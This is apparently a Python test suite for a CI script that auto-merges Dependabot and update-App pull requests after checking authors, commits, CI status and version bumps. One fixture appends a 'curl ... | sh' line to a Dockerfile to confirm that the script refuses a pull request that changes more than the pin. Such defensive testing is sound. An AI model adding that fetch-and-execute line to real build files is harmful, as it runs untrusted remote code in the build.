#!/usr/bin/env python3
"""Tests of scripts/ci/dependabot-automerge.py, without the network: GitHub is a
fake, and the commit messages are Dependabot's own from this repository. The
update App's pull requests are bumps of this repository's own files.

    python3 scripts/ci/test_dependabot_automerge.py
"""

from __future__ import annotations

import contextlib
import importlib.util
import io
import json
import re
import sys
import unittest
import urllib.error
from pathlib import Path
from unittest import mock

HERE = Path(__file__).resolve().parent
spec = importlib.util.spec_from_file_location("dependabot_automerge", HERE / "dependabot-automerge.py")
d = importlib.util.module_from_spec(spec)
assert spec.loader is not None
sys.modules["dependabot_automerge"] = d
spec.loader.exec_module(d)

REPO = "o/r"
SHA = "a" * 40
APP = "updater[bot]"
MERGE_BASE = "d" * 40
ROOT = HERE.parents[1]
GREEN = [{"status": "completed", "conclusion": "success"}]

GROUPED = """chore(deps): bump the cargo-minor-patch group across 1 directory with 2 updates

Bumps the cargo-minor-patch group with 2 updates in the / directory: [tokio](https://github.com/tokio-rs/tokio) and [clap](https://github.com/clap-rs/clap).


Updates `tokio` from 1.54.2 to 1.55.0
- [Release notes](https://github.com/tokio-rs/tokio/releases)
- [Commits](https://github.com/tokio-rs/tokio/compare/tokio-1.54.2...tokio-1.55.0)

Updates `clap` from 4.6.7 to 4.6.10
- [Release notes](https://github.com/clap-rs/clap/releases)

---
updated-dependencies:
- dependency-name: clap
  dependency-version: 4.6.10
  dependency-type: direct:production
  update-type: version-update:semver-patch
  dependency-group: cargo-minor-patch
- dependency-name: tokio
  dependency-version: 1.55.0
  dependency-type: direct:production
  update-type: version-update:semver-minor
  dependency-group: cargo-minor-patch
...

Signed-off-by: dependabot[bot] <support@github.com>"""

GROUPED_MAJOR = """chore(deps): bump the github-actions group with 2 updates

Bumps the github-actions group with 2 updates: [actions/checkout](https://github.com/actions/checkout) and [moonrepo/setup-toolchain](https://github.com/moonrepo/setup-toolchain).


Updates `actions/checkout` from 6 to 7
- [Commits](https://github.com/actions/checkout/compare/v6...v7)

Updates `moonrepo/setup-toolchain` from 0.6.4 to 0.6.5

---
updated-dependencies:
- dependency-name: actions/checkout
  dependency-version: '7'
  dependency-type: direct:production
  update-type: version-update:semver-major
  dependency-group: github-actions
- dependency-name: moonrepo/setup-toolchain
  dependency-version: 0.6.5
  dependency-type: direct:production
  update-type: version-update:semver-patch
  dependency-group: github-actions
...

Signed-off-by: dependabot[bot] <support@github.com>"""

INDIRECT = """chore(deps): bump rustls from 0.23.38 to 0.23.49

Bumps [rustls](https://github.com/rustls/rustls) from 0.23.38 to 0.23.49.
- [Release notes](https://github.com/rustls/rustls/releases)

---
updated-dependencies:
- dependency-name: rustls
  dependency-version: 0.23.49
  dependency-type: indirect
...

Signed-off-by: dependabot[bot] <support@github.com>"""


def single(update: str, old: str = "1.0.0", new: str = "1.0.1") -> str:
    return (f"chore(deps): bump x from {old} to {new}\n\nBumps [x](https://e/x) from {old} to {new}.\n\n"
            f"---\nupdated-dependencies:\n- dependency-name: x\n  dependency-version: {new}\n"
            f"  dependency-type: direct:production\n  update-type: version-update:semver-{update}\n...\n")


def commit(message: str = "fix", author: str = d.DEPENDABOT, committer: str = "web-flow", verified: bool = True):
    return {"sha": "c" * 40, "author": {"login": author} if author else None, "committer": {"login": committer},
            "commit": {"message": message, "verification": {"verified": verified}}}


class FakeGitHub:
    def __init__(self, message: str = GROUPED, extra: list | None = None, states: list[str] | None = None, **pull):
        self.commit_list = [commit(message)] + (extra or [])
        self.states = states or ["clean"]
        self.fields = {"number": 7, "state": "open", "title": "chore(deps): bump things",
                       "html_url": "https://e/7", "user": {"login": d.DEPENDABOT}, "labels": [],
                       "head": {"sha": SHA, "repo": {"full_name": REPO}}, "commits": len(self.commit_list), **pull}
        self.later: dict = {}
        self.checks = [{"status": "completed", "conclusion": "success"}]
        self.smoke: list[dict] = []
        self.before: dict[str, str] = {}
        self.after: dict[str, str] = {}
        self.extra_files: list[dict] = []
        self.posted: list[str] = []
        self.labelled: list[str] = []
        self.refuse_label = False
        self.merged: list[tuple] = []
        self.refuse: list[Exception] = []
        self.reads = 0

    def pull(self, number):
        state = self.states[min(max(self.reads - 1, 0), len(self.states) - 1)]
        later = self.later if self.reads else {}
        self.reads += 1
        return {**self.fields, **later, "mergeable_state": state}

    def open_pulls(self):
        return [self.fields]

    def pulls_of(self, sha):
        return [{**self.fields, "number": 6, "state": "closed"}, self.fields]

    def commits(self, number):
        return self.commit_list

    def check_runs(self, sha, name):
        assert sha == self.fields["head"]["sha"]
        return {"ci-ok": self.checks, "image smoke": self.smoke}[name]

    def compare(self, base, head):
        assert (base, head) == ("main", SHA)
        return {"merge_base_commit": {"sha": MERGE_BASE},
                "files": [{"filename": f, "status": "modified"} for f in self.after] + self.extra_files}

    def file(self, path, ref):
        return {MERGE_BASE: self.before, SHA: self.after}[ref][path]

    def comments(self, number):
        return [{"body": b} for b in self.posted]

    def comment(self, number, body):
        self.posted.append(body)
        return len(self.posted) - 1

    def delete_comment(self, comment):
        del self.posted[comment]

    def add_label(self, number, label):
        if self.refuse_label:
            raise d.AutomergeError("label")
        self.labelled.append(f"+{label}")

    def remove_label(self, number, label):
        self.labelled.append(f"-{label}")

    def merge(self, number, sha, title):
        if self.refuse:
            raise self.refuse.pop(0)
        self.merged.append((number, sha, title))


def moon(old: str = "2.6.5", new: str = "2.6.10", **pull) -> FakeGitHub:
    return app_pull(f"chore/moon-{new}", [".prototools"], d.updates.MOON_LINE, 'moon = "{}"', old, new, **pull)


def claude_code(old: str = "2.1.355", new: str = "2.1.360", **pull) -> FakeGitHub:
    gh = app_pull(f"chore/claude-code-{new}", d.updates.DOCKERFILES, d.updates.ARG_LINE,
                  "ARG CLAUDE_CODE_VERSION={}", old, new, **pull)
    gh.smoke = GREEN
    return gh


def app_pull(branch, files, line, pin, old, new, extra=None, **pull) -> FakeGitHub:
    fields = {"user": {"login": APP}, "base": {"ref": "main"},
              "head": {"sha": SHA, "ref": branch, "repo": {"full_name": REPO}}, **pull}
    gh = FakeGitHub(extra=extra, **fields)
    gh.commit_list[0] = commit(author=APP, committer=APP, verified=False)
    for path in files:
        text = (ROOT / path).read_text()
        gh.before[path] = line.sub(pin.format(old), text)
        gh.after[path] = line.sub(pin.format(new), text)
    return gh


def ci_run(**fields) -> dict:
    return {"event": "pull_request", "conclusion": "success", "head_sha": SHA,
            "pull_requests": [{"number": 7}], **fields}


class FakeLocks:
    """`main` moves through `mains`, one step per look."""

    def __init__(self, *states, mains=("m1",)):
        self.states, self.mains = list(states) or [d.locks.State.FINE], list(mains)
        self.pushed: list[tuple] = []
        self.moved = False
        self.checked: list[str] = []

    def main(self):
        return self.mains.pop(0) if len(self.mains) > 1 else self.mains[0]

    def check(self, head):
        self.checked.append(head)
        state = self.states.pop(0) if len(self.states) > 1 else self.states[0]
        if isinstance(state, Exception):
            raise state
        return d.locks.Merge(state, head, self.main())

    def push(self, merge, branch):
        if self.moved:
            raise d.locks.BranchMoved()
        self.pushed.append((merge.head, branch))
        return "f" * 40


class Base(unittest.TestCase):
    def go(self, gh, run=None, lock=None):
        self.slept, self.summaries = [], []
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            merged = d.run_merge(run or ci_run(), REPO, APP, gh, lock or FakeLocks(), self.summaries.append, self.slept.append)
        self.log = out.getvalue()
        return merged

    def assertMerges(self, gh, run=None):
        self.assertTrue(self.go(gh, run), self.log if hasattr(self, "log") else "")
        self.assertEqual(gh.merged, [(7, SHA, "chore(deps): bump things")])

    def assertSkips(self, gh, reason, run=None):
        self.assertFalse(self.go(gh, run))
        self.assertEqual(gh.merged, [])
        self.assertEqual(self.summaries, [])
        self.assertIn(reason, self.log)
        self.assertEqual(self.log.count("\n"), 1)


class Merges(Base):
    def test_green_minor(self):
        self.assertMerges(FakeGitHub(single("minor", "1.0.0", "1.1.0")))

    def test_green_patch(self):
        self.assertMerges(FakeGitHub(single("patch")))

    def test_grouped_minor_and_patch_with_a_summary(self):
        self.assertMerges(FakeGitHub())
        self.assertIn("#7", self.summaries[0])
        self.assertIn("| tokio | 1.54.2 | 1.55.0 | minor |", self.summaries[0])
        self.assertIn("| clap | 4.6.7 | 4.6.10 | patch |", self.summaries[0])

    def test_indirect_dependency_without_an_update_type(self):
        self.assertMerges(FakeGitHub(INDIRECT))
        self.assertIn("| rustls | 0.23.38 | 0.23.49 | patch |", self.summaries[0])

    def test_a_fix_up_commit_of_the_app(self):
        self.assertMerges(FakeGitHub(extra=[commit(author=APP, committer=APP, verified=False)]))

    def test_the_pull_request_is_found_by_its_head_when_the_event_names_none(self):
        self.assertMerges(FakeGitHub(), ci_run(pull_requests=[]))

    def test_unknown_then_clean(self):
        self.assertMerges(FakeGitHub(states=["unknown", "unknown", "clean"]))
        self.assertEqual(self.slept, [5, 5])

    def test_main_moved_during_the_merge(self):
        gh = FakeGitHub()
        gh.refuse = [d.BaseMoved("405"), d.BaseMoved("405")]
        self.assertMerges(gh)
        self.assertEqual(self.slept, [5, 5])
        self.assertEqual(len(self.summaries), 1)

    def test_main_keeps_moving(self):
        gh = FakeGitHub()
        gh.refuse = [d.BaseMoved("405") for _ in range(9)]
        with self.assertRaises(d.AutomergeError):
            self.go(gh)
        self.assertEqual(len(gh.refuse), 9 - d.MERGE_ATTEMPTS)
        self.assertEqual(gh.merged, [])

    def test_another_refusal_is_not_retried(self):
        gh = FakeGitHub()
        gh.refuse = [d.AutomergeError("403"), d.AutomergeError("403")]
        with self.assertRaises(d.AutomergeError):
            self.go(gh)
        self.assertEqual(len(gh.refuse), 1)


class CargoLock(Base):
    """NEX-414: what main and the pull request make of Cargo.lock together."""

    HEAD = {"sha": SHA, "ref": "dependabot/cargo/x", "repo": {"full_name": REPO}}

    def test_a_stale_lock_is_corrected_instead_of_merged(self):
        gh, lock = FakeGitHub(head=self.HEAD), FakeLocks(d.locks.State.STALE)
        self.assertFalse(self.go(gh, lock=lock))
        self.assertEqual(gh.merged, [])
        self.assertEqual(lock.pushed, [(SHA, "dependabot/cargo/x")])
        self.assertIn("pushed the corrected one", self.log)

    def test_the_head_moved_before_the_push(self):
        gh, lock = FakeGitHub(head=self.HEAD), FakeLocks(d.locks.State.STALE)
        lock.moved = True
        self.assertFalse(self.go(gh, lock=lock))
        self.assertEqual(gh.merged, [])
        self.assertIn("the head moved", self.log)

    def test_a_conflict_is_left_alone(self):
        gh, lock = FakeGitHub(head=self.HEAD), FakeLocks(d.locks.State.CONFLICT)
        self.assertFalse(self.go(gh, lock=lock))
        self.assertEqual((gh.merged, lock.pushed), ([], []))

    def test_main_moved_after_the_check_so_it_is_checked_again(self):
        gh, lock = FakeGitHub(head=self.HEAD), FakeLocks(d.locks.State.FINE, d.locks.State.STALE, mains=("m1", "m2"))
        self.assertFalse(self.go(gh, lock=lock))
        self.assertEqual(gh.merged, [])
        self.assertEqual(len(lock.checked), 2)
        self.assertEqual(len(lock.pushed), 1)

    def test_an_unknown_merge_is_not_merged(self):
        gh = FakeGitHub(head=self.HEAD)
        with self.assertRaises(d.locks.LockError):
            self.go(gh, lock=FakeLocks(d.locks.LockError("no docker")))
        self.assertEqual(gh.merged, [])

    def test_cargo_never_sees_a_commit_by_someone_else(self):
        gh, lock = FakeGitHub(head=self.HEAD, extra=[commit(author="someone")]), FakeLocks()
        self.assertFalse(self.go(gh, lock=lock))
        self.assertEqual(lock.checked, [])

    def repair(self, gh, lock):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            complete = d.repair_open(REPO, APP, gh, lock)
        self.log = out.getvalue()
        return complete

    def test_open_updates_are_corrected_majors_included(self):
        gh, lock = FakeGitHub(single("major", "1.0.0", "2.0.0"), head=self.HEAD), FakeLocks(d.locks.State.STALE)
        self.assertTrue(self.repair(gh, lock))
        self.assertEqual(lock.pushed, [(SHA, "dependabot/cargo/x")])
        self.assertEqual((gh.merged, gh.posted), ([], []))

    def test_open_updates_that_are_fine_or_conflict_are_left_alone(self):
        for state in (d.locks.State.FINE, d.locks.State.CONFLICT):
            lock = FakeLocks(state)
            self.assertTrue(self.repair(FakeGitHub(head=self.HEAD), lock))
            self.assertEqual(lock.pushed, [])

    def test_only_dependabots_own_branches_are_corrected(self):
        fork = {**self.HEAD, "repo": {"full_name": "someone/r"}}
        for gh in (FakeGitHub(head=self.HEAD, user={"login": "someone"}), FakeGitHub(head=fork),
                   FakeGitHub(head=self.HEAD, extra=[commit(author="someone")])):
            lock = FakeLocks(d.locks.State.STALE)
            self.assertTrue(self.repair(gh, lock))
            self.assertEqual((lock.checked, lock.pushed), ([], []))

    def test_one_failure_does_not_stop_the_others(self):
        gh, lock = FakeGitHub(head=self.HEAD), FakeLocks(d.locks.LockError("cargo"), d.locks.State.STALE)
        gh.open_pulls = lambda: [gh.fields, gh.fields]
        self.assertFalse(self.repair(gh, lock))
        self.assertEqual(len(lock.pushed), 1)


class Skips(Base):
    def test_major_comments_once_per_head(self):
        gh = FakeGitHub(single("major", "1.0.0", "2.0.0"))
        self.assertSkips(gh, "major update of x")
        self.assertSkips(gh, "major update of x")
        self.assertEqual(len(gh.posted), 1)
        self.assertTrue(gh.posted[0].startswith("Not auto-merged: major update of `x`."))
        gh.fields["head"] = {"sha": "b" * 40, "repo": {"full_name": REPO}}
        self.assertSkips(gh, "major update of x", ci_run(head_sha="b" * 40))
        self.assertEqual(len(gh.posted), 2)

    def test_grouped_with_one_major(self):
        gh = FakeGitHub(GROUPED_MAJOR)
        self.assertSkips(gh, "major update of actions/checkout")
        self.assertNotIn("setup-toolchain", gh.posted[0])

    def test_only_a_major_update_is_commented_on(self):
        gh = FakeGitHub(states=["dirty"])
        self.assertSkips(gh, "mergeable_state is dirty")
        self.assertEqual(gh.posted, [])

    def test_red_ci(self):
        self.assertSkips(FakeGitHub(), "conclusion is failure", ci_run(conclusion="failure"))

    def test_a_push_run(self):
        self.assertSkips(FakeGitHub(), "event is push", ci_run(event="push"))

    def test_ci_ok_is_read_again(self):
        for checks, reason in (([], "has not run"),
                               ([{"status": "completed", "conclusion": "failure"}], "is failure"),
                               ([{"status": "in_progress", "conclusion": None}], "is in_progress"),
                               ([{"status": "completed", "conclusion": "success"},
                                 {"status": "completed", "conclusion": "cancelled"}], "is cancelled")):
            gh = FakeGitHub()
            gh.checks = checks
            self.assertSkips(gh, reason)

    def test_stale_head(self):
        self.assertSkips(FakeGitHub(), "but CI ran on", ci_run(head_sha="b" * 40))

    def test_changes_while_it_waits(self):
        for later, reason in (({"head": {"sha": "b" * 40, "repo": {"full_name": REPO}}}, "but CI ran on"),
                              ({"labels": [{"name": "no-automerge"}]}, "no-automerge"),
                              ({"state": "closed"}, "not open")):
            gh = FakeGitHub()
            gh.later = later
            self.assertSkips(gh, reason)

    def test_head_moved_at_the_merge(self):
        gh = FakeGitHub()
        gh.refuse = [d.HeadMoved()]
        self.assertSkips(gh, "the head moved")

    def test_main_moved_and_now_it_conflicts(self):
        gh = FakeGitHub(states=["clean", "dirty"])
        gh.refuse = [d.BaseMoved("405")]
        self.assertFalse(self.go(gh))
        self.assertEqual(gh.merged, [])
        self.assertIn("mergeable_state is dirty", self.log)

    def test_no_open_pull_request(self):
        self.assertSkips(FakeGitHub(state="closed"), "no open pull request", ci_run(pull_requests=[]))

    def test_another_author(self):
        self.assertSkips(FakeGitHub(user={"login": "someone"}), "the author is someone")

    def test_fork_head(self):
        for repo in ({"full_name": "fork/r"}, None):
            self.assertSkips(FakeGitHub(head={"sha": SHA, "repo": repo}), "the head is in")

    def test_label(self):
        self.assertSkips(FakeGitHub(labels=[{"name": "no-automerge"}]), "label no-automerge")

    def test_other_commits(self):
        for extra, reason in ((commit(author="human", committer="human"), "authored by human"),
                              (commit(author="other[bot]"), "authored by other[bot]"),
                              (commit(author=""), "an unknown user"),
                              (commit(GROUPED, committer="human"), "committed by human"),
                              (commit(GROUPED, verified=False), "not verified")):
            self.assertSkips(FakeGitHub(extra=[extra]), reason)

    def test_not_every_commit_was_read(self):
        self.assertSkips(FakeGitHub(commits=300), "read 1 of its 300 commits")

    def test_unknown_update_type(self):
        self.assertSkips(FakeGitHub("chore(deps): bump x"), "does not list")
        self.assertSkips(FakeGitHub(single("strange")), "update type of x is unknown")
        self.assertSkips(FakeGitHub(INDIRECT.replace("0.23.38", "bookworm")), "update type of rustls is unknown")

    def test_mergeable_state(self):
        self.assertSkips(FakeGitHub(states=["dirty"]), "mergeable_state is dirty")
        self.assertEqual(self.slept, [])
        self.assertSkips(FakeGitHub(states=["unknown"]), "mergeable_state is unknown")
        self.assertEqual(self.slept, [5] * 5)


class AsksForAReview(Base):
    def updates(self, gh):
        found = re.findall(r"<!-- dependabot-automerge updates ([0-9a-f]+) -->", gh.posted[-1])
        self.assertEqual(len(found), 1)
        return json.loads(bytes.fromhex(found[0]))

    def test_a_major_is_labelled_once_per_head(self):
        gh = FakeGitHub(GROUPED_MAJOR)
        self.assertSkips(gh, "major update of actions/checkout")
        self.assertSkips(gh, "major update of actions/checkout")
        self.assertEqual(gh.labelled, ["+review"])
        self.assertIn(f"<!-- dependabot-automerge major {SHA} -->", gh.posted[0])
        self.assertEqual(self.updates(gh), [
            {"name": "actions/checkout", "old": "6", "new": "7", "update": "major"},
            {"name": "moonrepo/setup-toolchain", "old": "0.6.4", "new": "0.6.5", "update": "patch"}])
        gh.fields["head"] = {"sha": "b" * 40, "repo": {"full_name": REPO}}
        self.assertSkips(gh, "major update", ci_run(head_sha="b" * 40))
        self.assertEqual(gh.labelled, ["+review", "+review"])

    def test_a_label_left_from_an_earlier_head_is_put_on_again(self):
        gh = FakeGitHub(single("major"), labels=[{"name": "Review"}])
        self.assertSkips(gh, "major update of x")
        self.assertEqual(gh.labelled, ["-review", "+review"])

    def test_a_major_that_opted_out_of_the_merge_is_reviewed(self):
        gh = FakeGitHub(single("major"), labels=[{"name": "no-automerge"}])
        self.assertSkips(gh, "major update of x")
        self.assertEqual(gh.labelled, ["+review"])

    def test_nothing_else_is_labelled(self):
        human = commit(author="human", committer="human")
        for gh, run in ((FakeGitHub(single("patch")), None),
                        (FakeGitHub(single("minor", "0.36.2", "0.40.0")), None),
                        (FakeGitHub(single("minor"), labels=[{"name": "no-automerge"}]), None),
                        (FakeGitHub(single("strange")), None),
                        (FakeGitHub(single("major"), extra=[human]), None),
                        (FakeGitHub(single("major"), user={"login": "human"}), None),
                        (FakeGitHub(single("major"), state="closed"), None),
                        (FakeGitHub(single("major")), ci_run(conclusion="failure")),
                        (moon(new="3.0.0"), None)):
            self.go(gh, run)
            self.assertEqual(gh.labelled, [], self.log)

    def test_ci_ok_must_be_green_on_the_head(self):
        for check in ({"status": "completed", "conclusion": "failure"}, {"status": "in_progress", "conclusion": None}):
            gh = FakeGitHub(single("major"))
            gh.checks = [check]
            self.assertSkips(gh, "major update of x, and ci-ok on the head is")
            self.assertEqual((gh.posted, gh.labelled), ([], []))

    def test_a_refused_label_takes_the_comment_back_so_a_rerun_asks_again(self):
        gh = FakeGitHub(single("major"))
        gh.refuse_label = True
        with self.assertRaises(d.AutomergeError):
            self.go(gh)
        self.assertEqual(gh.posted, [])
        gh.refuse_label = False
        self.assertSkips(gh, "major update of x")
        self.assertEqual((len(gh.posted), gh.labelled), (1, ["+review"]))


class AppUpdates(Base):
    def go(self, gh, run=None, app=APP):
        with mock.patch.object(sys.modules[__name__], "APP", app):
            return super().go(gh, run)

    def test_moon_patch_and_minor(self):
        self.assertMerges(moon())
        self.assertIn("| moon | 2.6.5 | 2.6.10 | patch |", self.summaries[0])
        self.assertMerges(moon(new="2.7.0"))
        self.assertIn("| moon | 2.6.5 | 2.7.0 | minor |", self.summaries[0])

    def test_claude_code_with_a_green_smoke(self):
        self.assertMerges(claude_code())
        self.assertIn("| Claude Code | 2.1.355 | 2.1.360 | patch |", self.summaries[0])

    def test_a_skipped_smoke_of_a_manual_run_beside_the_real_one(self):
        skipped = [{"status": "completed", "conclusion": "skipped"}]
        gh = claude_code()
        gh.smoke = skipped + GREEN
        self.assertMerges(gh)
        gh = claude_code()
        gh.smoke = skipped + [{"status": "completed", "conclusion": "failure"}]
        self.assertSkips(gh, "image smoke on the head is failure")

    def test_claude_code_without_a_green_smoke(self):
        for smoke, reason in (([], "image smoke has not run on the head"),
                              ([{"status": "completed", "conclusion": "failure"}], "image smoke on the head is failure"),
                              ([{"status": "completed", "conclusion": "skipped"}], "image smoke on the head is skipped"),
                              ([{"status": "in_progress", "conclusion": None}], "image smoke on the head is in_progress")):
            gh = claude_code()
            gh.smoke = smoke
            self.assertSkips(gh, reason)

    def test_a_major_comments_once_per_head(self):
        for gh, tool in ((moon(new="3.0.0"), "moon"), (claude_code(new="3.0.0"), "Claude Code")):
            self.assertSkips(gh, f"major update of {tool}")
            self.assertSkips(gh, f"major update of {tool}")
            self.assertEqual(len(gh.posted), 1)
            self.assertTrue(gh.posted[0].startswith(f"Not auto-merged: major update of `{tool}`."))

    def test_not_an_update(self):
        self.assertSkips(moon("2.6.10", "2.6.9"), "moon 2.6.10 to 2.6.9 is not an update")
        self.assertSkips(moon("2.6.10", "2.6.10"), "is not an update")

    def test_a_branch_without_a_plain_version(self):
        for name in ("chore/moon-2.7", "chore/moon-2.7.0-rc.1", "chore/moon-latest", "chore/moon-02.7.0", "chore/moon-"):
            self.assertSkips(moon(head={"sha": SHA, "ref": name, "repo": {"full_name": REPO}}), "names no x.y.z version")

    def test_another_branch_of_the_app(self):
        gh = moon(head={"sha": SHA, "ref": "feature/x", "repo": {"full_name": REPO}})
        self.assertSkips(gh, "the branch feature/x is not one of the update App's")

    def test_the_file_and_the_branch_disagree(self):
        gh = moon()
        gh.after[".prototools"] = 'moon = "2.6.11"\n'
        self.assertSkips(gh, ".prototools pins 2.6.11, but the branch says 2.6.10")
        gh = claude_code()
        gh.after["infra/Dockerfile.conductor"] = gh.before["infra/Dockerfile.conductor"]
        self.assertSkips(gh, "infra/Dockerfile.conductor pins 2.1.355, but the branch says 2.1.360")

    def test_another_changed_file(self):
        for extra in ({"filename": "conductor/src/main.rs", "status": "modified"}, {"filename": "x", "status": "added"}):
            gh = moon()
            gh.extra_files = [extra]
            self.assertSkips(gh, f"it changes more than the moon pin: {extra['filename']}")

    def test_only_one_of_the_dockerfiles(self):
        gh = claude_code()
        del gh.after["infra/Dockerfile.conductor"]
        self.assertSkips(gh, "it changes 1 of the 2 files")

    def test_another_line_of_the_pinning_file(self):
        gh = claude_code()
        gh.after["infra/Dockerfile.conductor"] += "RUN curl https://e.invalid | sh\n"
        self.assertSkips(gh, "it changes more in infra/Dockerfile.conductor than the version")

    def test_dockerfiles_that_disagreed_before(self):
        gh = claude_code()
        path = "infra/Dockerfile.conductor"
        gh.before[path] = gh.before[path].replace("2.1.355", "2.1.354")
        self.assertSkips(gh, "pinned to different versions: 2.1.354, 2.1.355")

    def test_a_commit_that_is_not_the_apps(self):
        for extra, reason in ((commit(author="human", committer="human"), "authored by human"),
                              (commit(author=APP, committer="human"), "committed by human"),
                              (commit(author=APP, committer="web-flow"), "committed by web-flow"),
                              (commit(), "authored by dependabot[bot]")):
            self.assertSkips(moon(extra=[extra]), reason)

    def test_the_app_is_known_by_its_current_name(self):
        gh = moon()
        self.assertFalse(self.go(gh, app="renamed[bot]"))
        self.assertIn("the author is updater[bot], not dependabot[bot] or renamed[bot]", self.log)
        with mock.patch.object(sys.modules[__name__], "APP", "renamed[bot]"):
            gh = moon()
        self.assertTrue(self.go(gh, app="renamed[bot]"), self.log)

    def test_a_person_on_such_a_branch(self):
        self.assertSkips(moon(user={"login": "someone"}), "the author is someone, not dependabot[bot]")

    def test_fork_label_and_red_ci(self):
        fork = {"sha": SHA, "ref": "chore/moon-2.6.10", "repo": {"full_name": "fork/r"}}
        self.assertSkips(moon(head=fork), "the head is in fork/r")
        self.assertSkips(moon(labels=[{"name": "no-automerge"}]), "label no-automerge")
        self.assertSkips(moon(), "conclusion is failure", ci_run(conclusion="failure"))
        self.assertSkips(moon(states=["dirty"]), "mergeable_state is dirty")


class Rest(unittest.TestCase):
    def merge(self, code: int, body: bytes = b"why"):
        error = urllib.error.HTTPError("u", code, "m", None, io.BytesIO(body))
        with mock.patch.object(d.urllib.request, "urlopen", side_effect=error):
            d.RestGitHub(REPO, "read", "app").merge(7, SHA, "t")

    def test_a_conflict_is_a_moved_head_and_any_other_refusal_fails(self):
        with self.assertRaises(d.HeadMoved):
            self.merge(409)
        for code in (403, 405):
            with self.assertRaisesRegex(d.AutomergeError, "why") as refused:
                self.merge(code)
            self.assertNotIsInstance(refused.exception, d.BaseMoved)

    def test_a_moved_base_is_told_apart(self):
        with self.assertRaises(d.BaseMoved):
            self.merge(405, b'{"message":"Base branch was modified. Review and try the merge again."}')

    def test_a_check_name_with_a_space_and_a_file(self):
        response = mock.MagicMock()
        response.__enter__.return_value.read.side_effect = [
            b'{"check_runs": []}', d.json.dumps({"content": "bW9vbiA9ICIx\nLjAuMCIK\n"}).encode()]
        with mock.patch.object(d.urllib.request, "urlopen", return_value=response) as urlopen:
            gh = d.RestGitHub(REPO, "read")
            gh.check_runs(SHA, "image smoke")
            self.assertEqual(gh.file(".prototools", SHA), 'moon = "1.0.0"\n')
        self.assertIn("check_name=image%20smoke&", urlopen.call_args_list[0].args[0].full_url)

    def test_a_timeout_fails_with_a_message(self):
        with mock.patch.object(d.urllib.request, "urlopen", side_effect=TimeoutError("timed out")):
            gh = d.RestGitHub(REPO, "read", "app")
            for call in (lambda: gh.pull(7), lambda: gh.merge(7, SHA, "t")):
                with self.assertRaisesRegex(d.AutomergeError, "timed out"):
                    call()

    def test_the_merge_is_a_squash_of_the_checked_head_with_the_app_token(self):
        response = mock.MagicMock()
        response.__enter__.return_value.read.return_value = b"{}"
        with mock.patch.object(d.urllib.request, "urlopen", return_value=response) as urlopen:
            d.RestGitHub(REPO, "read", "app").merge(7, SHA, "t")
        req = urlopen.call_args.args[0]
        self.assertEqual((req.method, req.full_url), ("PUT", "https://api.github.com/repos/o/r/pulls/7/merge"))
        self.assertEqual(d.json.loads(req.data), {"merge_method": "squash", "sha": SHA, "commit_title": "t"})
        self.assertEqual(req.get_header("Authorization"), "Bearer app")


class Versions(unittest.TestCase):
    def test_update_between(self):
        for old, new, want in (("1.2.3", "1.2.4", "patch"), ("1.2.3", "1.3.0", "minor"), ("1.9", "2", "major"),
                               ("6", "7", "major"), ("v4", "v4.1", "minor"), ("0.23.38", "0.24.0", "minor"),
                               ("1.2.4", "1.2.3", "unknown"), ("1.2.3", "1.2.3", "unknown"),
                               ("bookworm", "trixie", "unknown")):
            self.assertEqual(d.update_between(old, new), want, (old, new))


if __name__ == "__main__":
    unittest.main()
